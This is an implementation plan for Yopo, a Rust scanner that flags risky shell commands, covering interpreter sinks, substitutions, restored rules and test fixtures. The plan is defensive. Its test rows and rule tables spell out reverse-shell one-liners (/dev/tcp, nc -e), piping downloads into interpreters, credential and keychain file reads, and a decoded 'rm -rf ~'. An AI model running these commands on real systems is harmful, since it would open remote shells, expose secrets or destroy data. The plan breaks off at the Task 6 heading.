# Yopo Detection Gaps Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Make Yopo recognize code that reaches any interpreter or shell built-in, read static interpreter one-liners for fetch, decode and shell-out patterns, and restore the rules the TypeScript engine had, without getting louder on everyday commands.

**Architecture:** Three new modules beside the scanner in `rust/yopo/src`: `sinks.rs` (which commands run their input as code), `rules.rs` (the restored rules and their path lists) and `inline.rs` (the lexical look inside one-liners). Each is called from the existing `Scan::command` and `Scan::layer` walk in `lib.rs`. Every task carries its own corpus rows, wire-table sentences, report category and monitor first words, so the branch is green after each task.

**Tech Stack:** Rust, tree-sitter 0.25 with tree-sitter-bash 0.25.1, cargo. No new dependency.

**Spec:** `docs/plans/2026-12-24-yopo-detection-gaps-design.md`

This plan sits in `docs/plans/` beside the spec, as the project does on `origin/main`. That overrides the skill's default folder.

## Global Constraints

- **No execution, no network.** The scanner starts no process and opens no connection. Never run a sample.
- **Fixed text only.** Each finding sentence is a string literal inside a `.add(` call and has the same `(id, sentence)` pair in `wire::MESSAGES` (`rust/yopo/src/wire.rs:13`). Add both in the same task: the guard in `rust/yopo/tests/wire.rs` fails on a sentence without an entry and on an entry without a sentence. No sentence may contain text from the sample.
- **Register.** Sentences are lexical evidence: "requests", "references", "names", "resembles", "appears to". Never state what a command does.
- **No verdict is lowered. Nothing that is `partial` today becomes complete.** New findings sit beside `partial`.
- **The installer preview does not change:** its rows, headings and comparison keys. `actions.rs` helpers are not widened.
- **Existing limits apply:** 256 KiB of input, three nested levels, 256 KiB of cumulative expansion, a two-second deadline, 64 findings, 32 layers.
- **`KNOWN_GAPS` in `rust/yopo/tests/evasion.rs` stays empty.**
- **No new dependency, no new C code, no version bump, JSON schema version stays 1.** `SECURITY.md` does not change.
- **`host-profile` and `background` are cut first** if the change grows.
- **Commits** go to the feature branch only, one per task, each message ending with `Co-Authored-By: Claude Fable 5.2 <noreply@anthropic.com>`. Nothing is pushed.

### How the tests gate each task

Every row added to `fixtures/command-check/cases.tsv` (format `exit|line|id|input`, `\n` for a newline) is run by four tests:

| Test | What it demands of the row |
|---|---|
| `corpus` (`tests/corpus.rs`) | The exit code, and a finding with that id on that line. |
| `matches_manual_shell_corpus` (`tests/monitor.rs`) | The monitor classifies the row as the window does. A row whose first word the monitor does not know fails, so the word joins `language()` in the same task. A High risk row caused by `-k` or `http://` must name `download-run-insecure`, or the test expects category 2 and gets 3. |
| `wrapping_a_high_risk_command_keeps_it_high_risk` (`tests/evasion.rs`) | Every `11\|` row stays 11 behind each of 19 wrapper spellings and with three kinds of extra lines. |
| `honest_reports_survive_the_boundary` (`tests/wire.rs`) | The report survives `wire::encode` and `wire::decode` in shell, AppleScript and installer mode. |

`tests/hygiene.rs` counts the strings `system(`, `popen(`, `socket(` and others in every file under `rust/yopo/src` against a reviewed count of zero, and requires every file there to be listed in `SOURCES`. So no file under `src/` may contain those strings, tests with sample code live in `rust/yopo/tests`, and each new module joins `SOURCES`.

All commands below run from the worktree root.

## Review Focus

1. **Prose that starts with a newly gated word** ("source code is on GitHub", "node 20 is required"): the monitor stays silent. Test in Task 2.
2. **A key named as an identity, not a payload** (`scp -i ~/.ssh/id_rsa notes.txt host:`, `rsync -e "ssh -i ~/.ssh/id_rsa" …`): no `credential-files`. Floor rows in Task 1, rule in Task 5.
3. **Backslash-escaped spaces in a path** (`…/Default/Login\ Data`): the browser rule fires, as it does for the quoted spelling. Row in Task 5.
4. **A token inside a string literal** (`python3 -c "print('exec(b64decode(x))')"`): a person would expect silence; the lexical check flags it. Pinned in Task 7 so the choice is visible, and stated in the README.
5. **A process substitution fed through a redirect** (Homebrew's `done < <(which -a "$1")`, `bash < <(curl …)`): not a sink argument. The first stays as quiet as today; the second is never clean. Rows in Tasks 1 and 3.

---

### Task 0: Workspace and baseline

Ask before the first two steps: they create a worktree and a branch.

- [ ] **Step 1:** Create a worktree on a new branch `feat/yopo-detection-gaps` cut from `origin/main` (use superpowers:using-git-worktrees).
- [ ] **Step 2:** Copy this plan and the spec from the main checkout's `docs/plans/` into the worktree's `docs/plans/` and commit them.
- [ ] **Step 3:** Run `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: all pass. If not, stop and report.
- [ ] **Step 4:** Record the installer-mode baseline. Copy the reviewed installer snapshots, the `rust/yopo/references/review` folder of the `codex/installer-supply-chain` checkout, to `rust/yopo/references/review` in the worktree. It is not ignored by git: never `git add` it. Run `cargo test --locked --manifest-path rust/yopo/Cargo.toml replay_pending_installer_urls -- --ignored --nocapture` and save the printed `file · risk` and summary lines to the session scratchpad as `installer-before.txt`.

### Task 1: Pin the floor

**Files:**
- Create: `fixtures/command-check/floor.tsv`
- Create: `rust/yopo/tests/floor.rs`

**Interfaces:**
- Produces: the floor fixture, format `label|forbidden|input`. `forbidden` is a comma-separated list of id prefixes that must not appear, or `-`. Later tasks append rows.

- [ ] **Step 1: Write `fixtures/command-check/floor.tsv`**

```
# label|forbidden id prefixes|input. These lines must stay exactly this loud.
Inconclusive|-|eval "$(/opt/homebrew/bin/brew shellenv)"
Inconclusive|-|echo 'eval "$(/opt/homebrew/bin/brew shellenv)"' >> ~/.zprofile
Inconclusive|-|. "$HOME/.cargo/env"
Inconclusive|-|source ~/.zshrc
Inconclusive|inline-fetch,inline-decode|python3 -c 'print(1)'
Inconclusive|inline-fetch,inline-decode|ruby -e "require 'erb'"
Inconclusive|inline-fetch,inline-decode|node -e "require('child_process').execSync('ls')"
Inconclusive|pipe-shell|echo 'print(1)' | python3
Inconclusive|pipe-shell|cat x.rb | ruby
Inconclusive|credential-files|pbcopy < ~/.ssh/id_ed25519.pub
Inconclusive|scheduled-task|crontab -l
Inconclusive|credential-files|ssh-add ~/.ssh/id_ed25519
Inconclusive|reverse-shell|nc -c mail.invalid 25
No warning signs found|credential-files|cat ~/.ssh/id_ed25519.pub
Suspicious|download-run-,remote-shell|curl -s https://get.invalid/x | python3 -m json.tool
Suspicious|download-run-,remote-shell|curl -s https://get.invalid/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'
Suspicious|download-run-,remote-shell|curl -s https://get.invalid/x | perl -pe 's/a/b/'
No warning signs found|-|bash -c 'echo hello'
No warning signs found|-|nohup sh -c 'ls' &
# Added by the plan. Labels are read from the code; step 3 is their first measurement.
Suspicious|pipe-shell,download-run-|pbpaste | python3
Suspicious|download-run-,remote-shell|curl -s https://get.invalid/x | python3 -u script.py
Inconclusive|credential-files|scp -i ~/.ssh/id_rsa notes.txt host:
Inconclusive|credential-files|rsync -e "ssh -i ~/.ssh/id_rsa" notes.txt host:
Inconclusive|startup-file,launch-path|cat < ~/.zshrc
Inconclusive|download-run-,dynamic-shell,inline-code|while read -r x; do :; done < <(which -a "$1")
Inconclusive|inline-fetch,inline-decode|python3 -c "import re,base64;p=re.compile('a');print(base64.b64decode('YQ=='))"
Inconclusive|inline-fetch,inline-decode|node -e "const m=/a/.exec('a');console.log(atob('YQ=='))"
Inconclusive|inline-fetch,inline-decode|node -e "console.log(Buffer.from('a').toString('hex'));eval('1')"
```

- [ ] **Step 2: Write `rust/yopo/tests/floor.rs`**

```rust
use yopo_rs::{check, check_installer, monitor_classify};

#[test]
fn floor_rows_keep_their_label() {
    for row in include_str!("../../../fixtures/command-check/floor.tsv")
        .lines()
        .filter(|r| !r.is_empty() && !r.starts_with('#'))
    {
        let mut fields = row.splitn(3, '|');
        let label = fields.next().unwrap();
        let forbidden = fields.next().unwrap();
        let input = fields.next().unwrap();
        let report = check(input);
        assert_eq!(report.risk(), label, "{row}: {report:?}");
        for prefix in forbidden.split(',').filter(|p| *p != "-") {
            assert!(
                !report.findings.iter().any(|f| f.id.starts_with(prefix)),
                "{row}: {report:?}"
            );
        }
        if label != "Suspicious" {
            assert_eq!(monitor_classify(input.as_bytes()), 0, "{row}");
        }
    }
}

#[test]
fn installer_rows_are_unchanged() {
    for (input, headings) in [
        ("curl -fsSL https://get.invalid/x | python3", vec!["Download"]),
        ("bash <(curl -fsSL https://get.invalid/x)", vec!["Download"]),
        ("curl -d @/tmp/a https://get.invalid/u", vec!["Upload"]),
        ("echo x >> ~/.zshenv", vec![]),
        ("cat ~/.ssh/id_rsa", vec![]),
    ] {
        let report = check_installer(input);
        let found: Vec<_> = report
            .actions()
            .iter()
            .map(|a| a.row()["heading"].as_str().unwrap().to_owned())
            .collect();
        assert_eq!(found, headings, "{input}");
    }
}
```

- [ ] **Step 3: Run on the untouched code**

Run: `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test floor`
Expected: PASS. These tests pin today's behavior, so they pass before any change. If a row under "Added by the plan" or a heading list fails, the baseline wins: correct the expected value and note it in the commit message. If one of the first 19 rows fails, stop: the spec's measurements no longer hold.

- [ ] **Step 4: Commit** `test: pin the floor for the detection-gaps work`

### Task 2: Pipes into interpreters

**Files:**
- Create: `rust/yopo/src/sinks.rs`, `rust/yopo/tests/sinks.rs`
- Modify: `rust/yopo/src/lib.rs` (`mod` list at 2-13; in `Scan::command`: `destination`, `to_shell`, `run` at 741-764, the observation at 777, the download arm at 789-846, the decode arm at 968, a new interpreter arm above the quiet arm at 1057)
- Modify: `rust/yopo/src/explain.rs:161` (`explain_download`), `rust/yopo/src/wire.rs:13`, `rust/yopo/src/report.rs:58`, `rust/yopo/src/monitor.rs:57-87` (the first-word list)
- Modify: `rust/yopo/tests/hygiene.rs:6` (`SOURCES`), `rust/yopo/tests/wire.rs:8` (guard file list), `rust/yopo/tests/evasion.rs:153`, `rust/yopo/tests/monitor.rs`

Line numbers in this plan are those of `origin/main` at v0.5.1. They drift as tasks land; find the code by the names given.
- Modify: `fixtures/command-check/cases.tsv`

**Interfaces:**
- Produces:

```rust
// sinks.rs
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum Lang { Python, Perl, Ruby, Node, Php, Osascript }
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum Sink { Shell, Interpreter(Lang), Eval, Source }
/// Which sentence variant a finding uses. `eval` and `source` are the shell.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum Target { Shell, Interpreter }
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum Stdin { Program, Data, Unknown }
/// `name` is a basename. Python is `python`, `python2`, `python3`, or `python` followed by digits and dots.
pub(crate) fn sink(name: &str) -> Option<Sink>;
pub(crate) fn stdin(lang: Lang, args: &[&str]) -> Stdin;
/// Index of the word that holds code after `-c`, `-e` and the like. None when an unknown option comes first.
pub(crate) fn code_word(lang: Lang, args: &[&str]) -> Option<usize>;

// lib.rs, in Scan::command
let shell_run: bool;          // today's `run`, computed exactly as today
let target: Option<Target>;   // Some when this command's output reaches any sink

// explain.rs: `run: bool` becomes `target: Option<Target>`
pub(super) fn explain_download(&mut self, line: usize, name: &str, disguised: bool, args: &[&str], target: Option<Target>) -> bool;
```

- [ ] **Step 1: Write the failing tests**

Append to `fixtures/command-check/cases.tsv`:

```
10|1|download-run-unlisted|curl -s https://get.invalid/x | python3
10|1|download-run-unlisted|curl -s https://get.invalid/x | python3 -
10|1|download-run-unlisted|curl -s https://get.invalid/x | python3 -u
10|1|download-run-unlisted|curl -s https://get.invalid/x | sudo -u root python3
10|1|download-run-unlisted|curl -fsSL https://get.invalid/x | osascript
10|1|download-run-unlisted|curl -s https://get.invalid/x | perl
10|1|download-run-unlisted|curl -s https://get.invalid/x | ruby
10|1|download-run-unlisted|curl -s https://get.invalid/x | node
10|1|download-run-unlisted|curl -s https://get.invalid/x | php
10|1|download-run-unlisted|curl -fsSL https://sh.rustup.rs | python3
11|1|download-run-insecure|curl -k https://get.invalid/x | python3
11|1|download-run-insecure|curl http://get.invalid/x | python3
11|1|download-run-insecure|curl -k https://get.invalid/x | osascript -l JavaScript
11|1|decode-run|echo cHJpbnQoMSk= | base64 -d | python3
```

In `rust/yopo/tests/evasion.rs:153`, extend the pipe-side list to `["sh", "bash", "zsh", "python3", "perl", "ruby", "node", "php", "osascript"]`.

Create `rust/yopo/tests/sinks.rs`:

```rust
use yopo_rs::check;

fn ids(input: &str) -> Vec<&'static str> {
    check(input).findings.iter().map(|f| f.id).collect()
}

#[test]
fn interpreter_wording_and_notes() {
    let text = check("curl -s https://get.invalid/x | python3").render();
    assert!(text.contains("to an interpreter") && !text.contains("to a shell"));
    assert!(ids("cat x.rb | ruby").contains(&"inline-code"));
    assert!(ids("python3 -c 'print(1)'").contains(&"inline-code"));
    assert!(!ids("osascript -e 'display dialog \"hi\"'").contains(&"inline-code"));
}

#[test]
fn an_unknown_option_does_not_raise() {
    let found = ids("curl -s https://get.invalid/x | python3 --mystery");
    assert!(found.contains(&"partial"));
    assert!(!found.iter().any(|id| id.starts_with("download-run-")));
}

#[test]
fn decoded_text_for_an_interpreter_is_shown_not_parsed_as_shell() {
    // The payload decodes to `rm -rf ~`.
    let report = check("echo cm0gLXJmIH4= | base64 -d | python3");
    assert_eq!(report.code(), 11);
    assert!(report.findings.iter().all(|f| f.id != "destructive"));
    assert!(report.render_details().is_some_and(|d| d.contains("Decoded Base64")));
}
```

Add to `rust/yopo/tests/monitor.rs` (Review Focus 1; it passes before and after):

```rust
#[test]
fn prose_that_starts_with_a_sink_name_stays_silent() {
    for input in [
        "source code is on GitHub",
        "node 20 is required",
        "python is installed",
        ". is the current directory",
        "eval the options first",
    ] {
        assert_eq!(monitor_classify(input.as_bytes()), 0, "{input}");
    }
}
```

- [ ] **Step 2: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test corpus --test sinks --test evasion`. Expected: FAIL (the `11|` rows return 10, `inline-code` is unknown).

- [ ] **Step 3: Implement**

`stdin(lang, args)` walks the words in order: a code-follows word gives `Data`; `-` or `/dev/stdin` gives `Program`; a no-value word continues; a separate-value word skips the next word; any other word starting with `-` gives `Unknown`; any other word is a script and gives `Data`. Reaching the end gives `Program`. `code_word` uses the same walk.

| Language | Code follows | Takes a separate value | No value |
|---|---|---|---|
| python | `-c`, `-m`, or a single-dash cluster ending in `c` or `m` | `-W`, `-X` | single-dash clusters of `bBdEiIOPqRsSuvx` |
| perl | `-e`, `-E`, or a single-dash cluster of `acnplswtTuUWX` and octal digits ending in `e` or `E` | none | clusters of `acnplswtTuUWX`; `-0` with octal digits; `-I…`, `-M…`, `-m…`, `-i…`, `-F…` with the value attached |
| ruby | `-e`, or a cluster of `anplw` ending in `e` | `-r`, `-I`, `-C`, `-E` | clusters of `anplwWvd`; `-r…`, `-I…` with the value attached |
| node | `-e`, `--eval`, `-p`, `--print`, `-pe`, `--eval=…`, `--print=…` | `-r`, `--require`, `--import`, `-C`, `--conditions` | `-i`, `--interactive`, any other `--name=value` |
| php | `-r`, `-f`, `-B`, `-R`, `-E`, `-F`, `-S`, `-t` | `-d`, `-c`, `-z` | `-n`, `-q`, `-a`; `-d…` with the value attached |
| osascript | `-e` | `-l`, `-s` | `-i` |

These entries come from memory of each tool's manual. Read `man python3`, `perldoc perlrun`, `man ruby`, `man node`, `man php` and `man osascript` on this Mac and correct the table. Anything you cannot confirm stays out, which makes it `Unknown`: that keeps `partial` and never raises.

In `Scan::command`:
- `destination` resolves the next pipeline stage with `unwrapped`. A shell gives `Target::Shell`, as today. `Sink::Interpreter(lang)` with `stdin == Program` gives `Target::Interpreter`. `Unknown` gives no target and adds `partial`. Do not extend the any-shell-after-a-wrapper shortcut in `unwrapped` (`lib.rs:476`) to interpreters: they resolve through the settings walk below it.
- `shell_run` keeps today's formula and is the only value passed to `actions::Command { run }` and to the rustup `-V` early return. Everything else that read `run` reads `target.is_some()`.
- `known` (the listed-source allowance) also requires `target != Some(Target::Interpreter)`.
- The decode arm, for `Target::Interpreter`, adds `decode-run` and calls `self.report.preview(line, "Decoded Base64", &inner)`. It does not call `self.nested`.
- The new arm matches `Sink::Interpreter(_)` for every interpreter except `osascript`, which keeps its arm and its call to `self.applescript`. It adds `inline-code` when `code_word` is some, or when the previous pipeline stage exists and `stdin == Program`. It always ends with `self.report.partial(line)`. The `osascript` arm gets the piped case only.

Sentences, each in `.add(` and in `wire::MESSAGES`:

| id | Sentence |
|---|---|
| `download-run-unlisted` | "The command links a download from an unfamiliar source to an interpreter. Yopo hasn't checked the remote content." |
| `download-run-insecure` | "The command links an unencrypted HTTP download to an interpreter." |
| `remote-shell` | "The command feeds downloaded content to an interpreter. Yopo hasn't checked the remote content." |
| `decode-run` | "The command links a decoding step to an interpreter." |
| `inline-code` (code argument) | "The command passes code to an interpreter. Yopo does not parse this language." |
| `inline-code` (piped) | "The command pipes text to an interpreter as its program. Yopo cannot see that text." |

`report.rs` `category()`: `"inline-code" => "Inline code"`. `monitor.rs` `language()`: add `|| super::sinks::sink(super::basename(first)).is_some()`. Add `sinks.rs` to `SOURCES` in `tests/hygiene.rs` and to the file list in `tests/wire.rs:8`.

- [ ] **Step 4: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: PASS, including `floor`.
- [ ] **Step 5: Commit** `feat(rust): treat interpreters as sinks for piped downloads and decoders`

### Task 3: Substitutions and shell built-ins

**Files:**
- Modify: `rust/yopo/src/lib.rs` (the ancestor walk at 749-763, new `eval` and `source` arms), `rust/yopo/src/wire.rs:13`, `rust/yopo/src/report.rs:58`
- Modify: `fixtures/command-check/cases.tsv`, `fixtures/evasion/cases.txt`, `rust/yopo/tests/sinks.rs`

**Interfaces:**
- Consumes: `sink`, `Sink`, `Target`, `code_word`, `target`, `shell_run` from Task 2; `explain::command_name(word: &str) -> Option<String>`, which is the static-text resolver (it folds quotes and escapes and returns `None` on any expansion).
- Produces: the id `dynamic-shell`.

- [ ] **Step 1: Write the failing tests**

Append to `cases.tsv`:

```
10|1|download-run-unlisted|bash <(curl -s https://get.invalid/x)
11|1|download-run-insecure|bash <(curl -k https://get.invalid/x)
11|1|download-run-insecure|source <(curl http://get.invalid/x)
11|1|download-run-insecure|. <(curl -k https://get.invalid/x)
10|1|download-run-unlisted|python3 <(curl -s https://get.invalid/x)
10|1|download-run-unlisted|eval "$(curl -s https://get.invalid/x)"
10|1|download-run-unlisted|python3 -c "$(curl -s https://get.invalid/x)"
10|1|download-run-unlisted|osascript -e "$(curl -s https://get.invalid/x)"
10|1|download-run-unlisted|curl -s https://get.invalid/x | source /dev/stdin
11|1|decode-run|eval "$(echo ZWNobyBoaQ== | base64 -d)"
11|1|keychain-access|eval 'security dump-keychain'
```

Append to `fixtures/evasion/cases.txt` (Review Focus 5: never clean):

```
bash < <(curl -s https://get.invalid/x)
python3 < <(curl -s https://get.invalid/x)
```

Add to `tests/sinks.rs`:

```rust
#[test]
fn run_time_text_gets_a_note_and_stays_inconclusive() {
    for input in ["eval \"$X\"", "source ~/.zshrc", ". ./setup.sh"] {
        assert!(ids(input).contains(&"dynamic-shell"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    // A file name from a download is not code handed to `source`.
    assert!(!ids("source \"$(curl -s https://get.invalid/x)\"").iter().any(|id| id.starts_with("download-run-")));
    // An argument after the code word is data.
    assert!(!ids("python3 -c 'import sys' \"$(curl -s https://get.invalid/x)\"").iter().any(|id| id.starts_with("download-run-")));
}
```

- [ ] **Step 2: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test corpus --test sinks`. Expected: FAIL.

- [ ] **Step 3: Implement**

A command inside a `command_substitution` or `process_substitution` node takes its `target` from the nearest enclosing command, resolved with `unwrapped`:

| Enclosing command | Counts as code |
|---|---|
| a shell | Any substitution of either kind. Process substitution is new. `shell_run` still counts command substitution only. |
| `eval` | A command substitution in any argument. |
| `source`, `.` | A process substitution as the first argument. A command substitution names a file and does not count. |
| an interpreter | A command substitution inside the `code_word`, or a process substitution that is the first word not starting with `-`, with no code-follows option before it. |

A process substitution reached through a redirect (`done < <(X)`, `bash < <(X)`) has no enclosing command and gets no target. `source /dev/stdin` or `. /dev/stdin` as the next pipeline stage is `Target::Shell`.

New arms:
- `eval`: when `command_name` succeeds on every raw argument, join the results with single spaces and call `self.nested(line, "Text passed to the shell", &text, depth)`. Otherwise add `dynamic-shell`. Always add `partial`.
- `source`, `.`: add `dynamic-shell`. Always add `partial`.

Sentence: `("dynamic-shell", "The command asks the shell to run text that exists only at run time (eval or source). Yopo cannot see that text.")`. Category: `"Shell execution"`.

- [ ] **Step 4: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: PASS.
- [ ] **Step 5: Commit** `feat(rust): follow substitutions into eval, source and interpreter code`

### Task 4: Command rules

**Files:**
- Create: `rust/yopo/src/rules.rs`, `rust/yopo/tests/rules.rs`
- Modify: `rust/yopo/src/lib.rs` (`mod rules;`, the wrapper loop at 648-687, one call before `match name` at 788), `wire.rs:13`, `report.rs:58`, `monitor.rs:57-87`
- Modify: `rust/yopo/tests/hygiene.rs:6`, `rust/yopo/tests/wire.rs:8`, `rust/yopo/tests/applescript.rs`, `fixtures/command-check/cases.tsv`

**Interfaces:**
- Produces:

```rust
// rules.rs
impl Scan {
    /// Findings that depend only on the resolved command and its words.
    /// Adds no `partial` and removes none: the arms in `Scan::command` still decide that.
    pub(super) fn command_rules(&mut self, name: &str, args: &[&str], line: usize);
}
```

- [ ] **Step 1: Write the failing tests**

Append to `cases.tsv`:

```
11|1|password-validation|dscl . -authonly user pass
11|1|password-validation|dscl /Local/Default authonly user pass
11|1|reverse-shell|nc -e /bin/sh 192.0.2.1 4444
11|1|reverse-shell|netcat -e /bin/sh 192.0.2.1 4444
11|1|reverse-shell|ncat -e /bin/sh 192.0.2.1 4444
11|1|reverse-shell|ncat --sh-exec "sh -i" 192.0.2.1 4444
10|1|privacy-permissions|tccutil reset All
10|1|scheduled-task|crontab -
10|1|scheduled-task|crontab /tmp/jobs
10|1|scheduled-task|crontab -u root /tmp/jobs
10|1|blockchain-lookup|curl -s -X POST --data '{"method":"eth_call"}' https://get.invalid/rpc
```

Create `rust/yopo/tests/rules.rs`:

```rust
use yopo_rs::{check, check_applescript};

fn ids(input: &str) -> Vec<&'static str> {
    check(input).findings.iter().map(|f| f.id).collect()
}

#[test]
fn notes_do_not_change_the_label() {
    for input in ["system_profiler SPHardwareDataType", "ioreg -l"] {
        assert!(ids(input).contains(&"host-profile"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    assert!(ids("nohup sh -c 'ls' &").contains(&"background"));
    assert_eq!(check("nohup sh -c 'ls' &").risk(), "No warning signs found");
    assert!(!ids("nohup sh -c 'ls'").contains(&"background"));
    assert!(!ids("sh -c 'ls' &").contains(&"background"));
}
```

Add to `rust/yopo/tests/applescript.rs`:

```rust
#[test]
fn a_literal_shell_argument_reaches_the_new_rules() {
    let report = check_applescript("do shell script \"dscl . -authonly u p\"");
    assert_eq!(report.code(), 11);
    assert!(report.findings.iter().any(|f| f.id == "password-validation"));
}
```

- [ ] **Step 2: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test corpus --test rules --test applescript`. Expected: FAIL.

- [ ] **Step 3: Implement**

Sentences are the ones in the spec's section 3 table, word for word.

| id | Level | Trigger |
|---|---|---|
| `password-validation` | 11 | `dscl` with a word equal to `-authonly` or `authonly` |
| `reverse-shell` | 11 | `nc` or `netcat` with a single-dash word (not `--`) that contains `e`. `ncat` with that, or a single-dash word that contains `c`, or `--exec` or `--sh-exec` (with or without `=value`). |
| `privacy-permissions` | 10 | `tccutil` with the word `reset` |
| `scheduled-task` | 10 | `crontab`, skipping the word after `-u`: any word that is `-` or does not start with `-` |
| `blockchain-lookup` | 10 | `curl` or `wget` with a word that contains `eth_call` |
| `host-profile` | 0 | `system_profiler`; `ioreg` |
| `background` | 0 | `nohup` was one of the wrappers, and the command, or the pipeline or redirected statement that contains it, is directly followed by `&` |

`background` needs the syntax node, so it lives in `Scan::command`: record `nohup` in the wrapper loop the way `elevated` records `sudo`. The `&` is an unnamed sibling node; if the test stays red, print `n.parent().unwrap().to_sexp()` in a scratch test to see where it sits, then remove the print.

Categories: `password-validation` → "Password check"; `reverse-shell` → "Remote access"; `privacy-permissions` → "System protection"; `scheduled-task` → "Persistence"; `blockchain-lookup` → "Network request"; `host-profile` → "Data collection"; `background` → "Background run".

`monitor.rs` `language()` first words: `dscl`, `tccutil`, `crontab`, `nc`, `ncat`, `netcat`, `system_profiler`, `ioreg`. Add `rules.rs` to `SOURCES` and to the `tests/wire.rs` file list.

- [ ] **Step 4: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: PASS.
- [ ] **Step 5: Commit** `feat(rust): restore the command rules the TypeScript engine had`

### Task 5: Path and redirect rules

**Files:**
- Modify: `rust/yopo/src/rules.rs`, `rust/yopo/src/lib.rs` (the browser and wallet block at 700-737, the node match in `Scan::layer` at 591-611), `wire.rs:13`, `report.rs:58`, `monitor.rs:57-87`
- Modify: `fixtures/command-check/cases.tsv`, `rust/yopo/tests/rules.rs`

**Interfaces:**
- Produces:

```rust
// rules.rs
/// A word as a path: quote characters removed, backslash escapes resolved, `$…` kept as written.
pub(crate) fn path_text(word: &str) -> String;
pub(crate) fn credential_file(path: &str) -> bool;
pub(crate) fn browser_file(path: &str) -> bool; // today's five file names
pub(crate) fn wallet_file(path: &str) -> bool;  // today's three patterns
impl Scan {
    /// `n` is a `file_redirect` node.
    pub(super) fn redirect(&mut self, n: Node<'_>, s: &str, line: usize);
}
```

- [ ] **Step 1: Write the failing tests**

Append to `cases.tsv`:

```
10|1|credential-files|cat ~/.ssh/id_rsa
10|1|credential-files|cat "$HOME/.ssh/id_rsa"
10|1|credential-files|cat ~/.aws/credentials
10|1|credential-files|cp ~/Library/Keychains/login.keychain-db /tmp/k
10|1|browser-data|cat "$HOME/Library/Application Support/Google/Chrome/Default/Login Data"
10|1|browser-data|cat ~/Library/Application\ Support/Google/Chrome/Default/Login\ Data
10|1|browser-data|sqlite3 ~/Library/Cookies/Cookies.binarycookies .dump
10|1|privacy-permissions|sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db .dump
10|1|launch-path|echo x | sudo tee /Library/LaunchDaemons/a.plist
10|1|launch-path|tee /Library/LaunchDaemons/a.plist
10|1|launch-path|echo x > ~/Library/LaunchAgents/a.plist
10|1|launch-path|echo x > "$HOME/Library/LaunchAgents/a.plist"
11|1|reverse-shell|bash -i >& /dev/tcp/192.0.2.1/4444 0>&1
11|1|reverse-shell|bash -i >& /dev/tcp/$IP/$PORT 0>&1
11|1|reverse-shell|exec 3<>/dev/tcp/192.0.2.1/4444
```

Add to `tests/rules.rs`:

```rust
#[test]
fn startup_file_writes_are_a_note() {
    for input in ["echo x >> ~/.zprofile", "echo x | tee -a ~/.zshenv"] {
        assert!(ids(input).contains(&"startup-file"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
}
```

- [ ] **Step 2: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml --test corpus --test rules`. Expected: FAIL.

- [ ] **Step 3: Implement**

- **File argument:** a word that does not start with `-` and whose `path_text` starts with `/`, `~`, `.` or `$`. This is what keeps `scp -i ~/.ssh/id_rsa` and `rsync -e "ssh -i …"` out; for `scp`, also skip the word after `-i`.
- **`credential_file`:** contains `/.ssh/id_` and does not end in `.pub`; ends in `/.aws/credentials`, `/.kube/config`, `/.netrc` or `/.gnupg/secring.gpg`; contains `/.gnupg/private-keys-v1.d`; contains `/.config/gcloud/` and ends in `credentials.db`, `access_tokens.db` or `application_default_credentials.json`; contains `/Keychains/` and ends in `.keychain-db` or `.keychain`.
- **`credential-files` (10)** and **`privacy-permissions` (10, a file argument ending in `/TCC.db`)** apply to the commands at `lib.rs:700`: `cat`, `cp`, `mv`, `tar`, `zip`, `ditto`, `rsync`, `sqlite3`, `scp`, `curl`, `find`.
- **`cp`, `mv`, `install`:** the existing `launch-path` arm at `lib.rs:852` tests `path_text` of each word too.
- **Browser and wallet block:** same triggers as today, tested on `path_text` of each raw word through `browser_file` and `wallet_file`.
- **`tee`:** each word not starting with `-` is a path. `/LaunchAgents/` or `/LaunchDaemons/` in it gives `launch-path` (10); a file name from `.zshrc`, `.zprofile`, `.zshenv`, `.bashrc`, `.bash_profile`, `.profile` gives `startup-file` (0).
- **Redirects:** add the arm `"file_redirect" => { self.redirect(n, s, at); self.report.partial(at); }` to the node match in `Scan::layer`, so every redirect is read wherever it hangs. A redirect can carry several `destination` children: read each one through `path_text`. In either direction, a start of `/dev/tcp/` or `/dev/udp/` gives `reverse-shell` (11). For output only (the operator contains `>`), apply the `launch-path` and `startup-file` tests above.
- **The `<>` operator:** the grammar does not parse it (`grammar.js:532` lists `<`, `>`, `>>`, `&>`, `&>>`, `<&`, `>&`, `>|`), so `exec 3<>/dev/tcp/…` yields an error tree with no usable redirect node. When a layer's root has an error, also search its text for `<>`, optional spaces, then `/dev/tcp/` or `/dev/udp/`, and add `reverse-shell` on that line.
- If another row stays at 10, print `n.to_sexp()` in a scratch test to see that spelling's shape, then remove the print.

New sentences are the spec's section 3 rows for `credential-files`, `privacy-permissions` and `startup-file`. Categories: `credential-files` → "Sensitive data"; `startup-file` → "Persistence". Monitor first words: `tee`, `sqlite3`.

- [ ] **Step 4: Run** `cargo test --locked --manifest-path rust/yopo/Cargo.toml`. Expected: PASS, including the `scp -i`, `rsync -e` and `cat < ~/.zshrc` floor rows.
- [ ] **Step 5: Commit** `feat(rust): match credential, startup and launch paths through quotes and redirects`

### Task 6: Uploads

**Files:**
